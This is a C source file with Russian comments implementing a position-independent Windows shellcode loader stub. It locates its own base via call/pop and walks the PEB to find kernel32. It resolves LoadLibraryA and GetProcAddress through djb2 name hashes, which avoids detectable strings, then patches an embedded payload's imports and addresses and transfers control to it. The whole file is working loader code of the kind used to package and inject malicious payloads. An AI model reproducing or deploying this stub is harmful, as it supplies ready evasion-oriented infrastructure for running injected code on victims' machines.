typedef unsigned char      u8;
typedef unsigned short     u16;
typedef unsigned int       u32;
typedef unsigned long long u64;
typedef int                i32;
typedef long long          i64;
typedef __UINTPTR_TYPE__   uintptr_t;

#ifdef _WIN64
typedef unsigned long long uptr;
#else
typedef unsigned int       uptr;
#endif

#define HDR_MAGIC 0x3153434Du   // "MCS1"

/* djb2-хеши имён (считаются генератором), вместо строк .rdata/стека:
   h = 5381; для wchar-имени модуля каждый символ |0x20, для экспорта - как есть */
#define H_KERNEL32      0x7040EE75u   /* L"kernel32.dll", wchar |0x20 */
#define H_LOADLIBRARYA  0x5FBFF0FBu   /* "LoadLibraryA"               */
#define H_GETPROCADDR   0xCF31BB1Fu   /* "GetProcAddress"             */

#pragma pack(push, 1)
typedef struct {
    u8  tramp[5]; /* E9 rel32 -> точка входа (трамплин, патчится генератором). Всегда call(ptr), независимо от наличия стаба */
    u32 magic;
    u32 flags;
    u32 n_imports;
    u32 n_va;
    u32 payload_rva;
    u32 payload_size;
    u32 imp_rva;
    u32 va_rva;
    u32 pool_rva;
    u32 iat_rva;
    u32 entry_rva;
    u8  reserved[15];
} BLOB_HDR; // 64 байт

typedef struct { // "User32:MessageBoxA:21:4"
    u32 dll_off;
    u32 fn_off;
    u32 patch_off;
    u32 disp;
    u8  flags; /* bit0: is_ord; bit1: x64 call/jmp-сайт -> танк (префикс FF 25 00 00 00 00 уже записан генератором в IAT) */
} IMP_REC; // 17 байт

typedef struct { // "VA:8:offset"
    u32 off;
    u8  size;
} VA_REC; // 5 байт
#pragma pack(pop)

#ifdef _WIN64
typedef void* (*LLA_t)(const char*);       /* Win64: одно соглашение */
typedef void* (*GPA_t)(void*, const char*);
#else
typedef void* (__attribute__((stdcall)) *LLA_t)(const char*);
typedef void* (__attribute__((stdcall)) *GPA_t)(void*, const char*);
#endif

/* ---------------------------------------------------------------------------
 * ENTRY — top-level asm, лежит в .text на ФИКСИРОВАННОМ смещении 0x40
 * (первые 64 байта .text — место под BLOB_HDR с трамплином, патчится генератором).
 * Самоопределение адреса: call/pop, base = pop-адрес - 5 - 64.
 * ------------------------------------------------------------------------- */
__asm__(
    ".text\n"
    ".globl sc_start\n"
    "sc_start:\n"
    ".space 64\n"                    /* BLOB_HDR (трамплин + поля), патчится генератором */
#ifdef _WIN64
    "sc_entry:\n"
    "  call 1f\n"                    /* 5 байт; пушит адрес следующей инсн. */
    "1: pop %rcx\n"                  /* rcx = sc_entry+6 */
    "  sub $69, %rcx\n"              /* 69 = 64(hdr) + 5(call) -> rcx = блоб  */
    "  jmp sc_main\n"                /* аргумент уже в rcx (Win64 ABI)        */
#else
    "sc_entry:\n"
    "  call 1f\n"
    "1: pop %eax\n"
    "  sub $69, %eax\n"
    "  push %eax\n"
    "  call _sc_main\n"              /* cdecl: база блоба как аргумент */
    "  add $4, %esp\n"
    "  ret\n"                        /* eax = результат sc_main */
#endif
);

/* ---------------------------------------------------------------------------
 * PEB -> Ldr -> InMemoryOrderModuleList -> ищем kernel32 по djb2-хешу имени
 * (регистронезависимо через |0x20). gs:[0x60] / fs:[0x30].
 * ------------------------------------------------------------------------- */
static void* find_kernel32(void) {
    uintptr_t peb;
#ifdef _WIN64
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb));
    uintptr_t head = *(uintptr_t*)(peb + 0x18) + 0x20;  /* Ldr->InMemoryOrderModuleList */
    const unsigned int off_base = 0x20;                 /* DllBase    от узла списка */
    const unsigned int off_name = 0x48;                 /* BaseDllName от узла списка */
#else
    __asm__ volatile ("mov %%fs:0x30, %0" : "=r"(peb));
    uintptr_t head = *(uintptr_t*)(peb + 0x0C) + 0x14;  /* Ldr->InMemoryOrderModuleList */
    const unsigned int off_base = 0x10;                 /* DllBase:      entry+0x18 = e+0x10 */
    const unsigned int off_name = 0x24;                 /* BaseDllName:  entry+0x2C = e+0x24, Buffer = e+0x28 */
#endif

    for (uintptr_t e = *(uintptr_t*)head; e && e != head; e = *(uintptr_t*)e) {
        u16 len = *(u16*)(e + off_name);
        u16* buf = *(u16**)(e + off_name + sizeof(void*));
        u32 h = 5381;
        for (u32 i = 0, n = len >> 1; i < n; i++)       /* хеш всего имени */
            h = h * 33 + (u16)(buf[i] | 0x20);
        if (h == H_KERNEL32)
            return (void*)*(uintptr_t*)(e + off_base);
    }
    return (void*)0;
}

/* ---------------------------------------------------------------------------
 * Ручной разбор export directory модуля: имя экспорта -> djb2-хеш, сравнение
 * с u32-константой. Никаких строковых литералов и буферов.
 * ------------------------------------------------------------------------- */
static void* exp_find(void* mod, u32 want) {
    u8* b = (u8*)mod;
    u8* nt = b + *(u32*)(b + 0x3C);              /* e_lfanew */
#ifdef _WIN64
    u8* opt = nt + 0x18;                         /* OptionalHeader */
    u32 exp_rva = *(u32*)(opt + 0x70);           /* DataDirectory[0] */
#else
    u8* opt = nt + 0x18;
    u32 exp_rva = *(u32*)(opt + 0x60);
#endif
    if (!exp_rva) return (void*)0;
    u8*  ex  = b + exp_rva;
    u32  n_names = *(u32*)(ex + 0x18);
    u32* names   = (u32*)(b + *(u32*)(ex + 0x20));
    u16* ords    = (u16*)(b + *(u32*)(ex + 0x24));
    u32* funcs   = (u32*)(b + *(u32*)(ex + 0x1C));

    for (u32 i = 0; i < n_names; i++) {
        const u8* en = b + names[i];
        u32 h = 5381;
        while (*en) h = h * 33 + *en++;
        if (h == want)
            return (void*)(b + funcs[ords[i]]);
    }
    return (void*)0;
}

/* ---------------------------------------------------------------------------
 * ГЛАВНАЯ ФУНКЦИЯ. base = начало блоба (= sc_start).
 * Идемпотентности нет: повторный вызов = повторная инициализация (VA-фиксы
 * неидемпотентны). Любая ошибка импорта -> немедленный 0xFFFFFFFF.
 * ------------------------------------------------------------------------- */
__attribute__((noinline, used))
u32 sc_main(u8* base) {
    BLOB_HDR* h = (BLOB_HDR*)base;
    if (h->magic != HDR_MAGIC) return 0xFFFFFFFFu;

    u8*      payload = base + h->payload_rva;
    u8*      iat     = base + h->iat_rva;
    IMP_REC* imp     = (IMP_REC*)(base + h->imp_rva);
    VA_REC*  va      = (VA_REC*)(base + h->va_rva);
    char*    pool    = (char*)(base + h->pool_rva);

    if (h->n_imports) {                      /* VA-only блоб: k32 не нужен вовсе */
        void* k32 = find_kernel32();
        if (!k32) return 0xFFFFFFFFu;
        LLA_t fLL  = (LLA_t)exp_find(k32, H_LOADLIBRARYA);
        GPA_t fGPA = (GPA_t)exp_find(k32, H_GETPROCADDR);
        if (!fLL || !fGPA) return 0xFFFFFFFFu;

        /* ---- импорты ---- */
        void* hmod = (void*)0;
        u32   last = 0xFFFFFFFFu;            /* кэш последней DLL */
        for (u32 i = 0; i < h->n_imports; i++) {
            IMP_REC* r = &imp[i];
            if (r->dll_off != last) { hmod = fLL(pool + r->dll_off); last = r->dll_off; }
            if (!hmod) return 0xFFFFFFFFu;

            void* fn = fGPA(hmod, r->flags & 1
                              ? (const char*)(uptr)r->fn_off
                              : pool + r->fn_off);
            if (!fn) return 0xFFFFFFFFu;

            u8* site = payload + r->patch_off;
#ifdef _WIN64
            if (r->flags & 2) {              /* call/jmp-сайт: танк, префикс уже в IAT */
                *(u64*)(iat + 6) = (u64)(uptr)fn;
                *(i32*)site = (i32)((i64)(uptr)iat - (i64)(uptr)(site + r->disp));
                iat += 16;
            } else {                         /* rip-relative данные: слот IAT */
                *(u64*)iat = (u64)(uptr)fn;
                *(i32*)site = (i32)((i64)(uptr)iat - (i64)(uptr)(site + r->disp));
                iat += 8;
            }
#else
            if (r->flags & 2)                /* x86: rel32 всегда дотянется, прямо на fn */
                *(i32*)site = (i32)((i64)(uptr)fn - (i64)(uptr)(site + r->disp));
            else {
                *(u32*)iat  = (u32)(uptr)fn;
                *(u32*)site = (u32)(uptr)iat; /* x86 не умеет rip-relative: imm32 сайта <- АБСОЛЮТНЫЙ адрес слота IAT */
                iat += 4;
            }
#endif
        }
    }

    /* ---- VA-фиксы (val += base), НЕ идемпотентны ---- */
    for (u32 i = 0; i < h->n_va; i++) {
        u8* p = payload + va[i].off;
        if (va[i].size == 8) *(u64*)p += (u64)(uptr)payload;
        else                 *(u32*)p += (u32)(uptr)payload;
    }

    if (h->entry_rva)
        return ((u32(*)(void))(base + h->entry_rva))();
    return 0;
}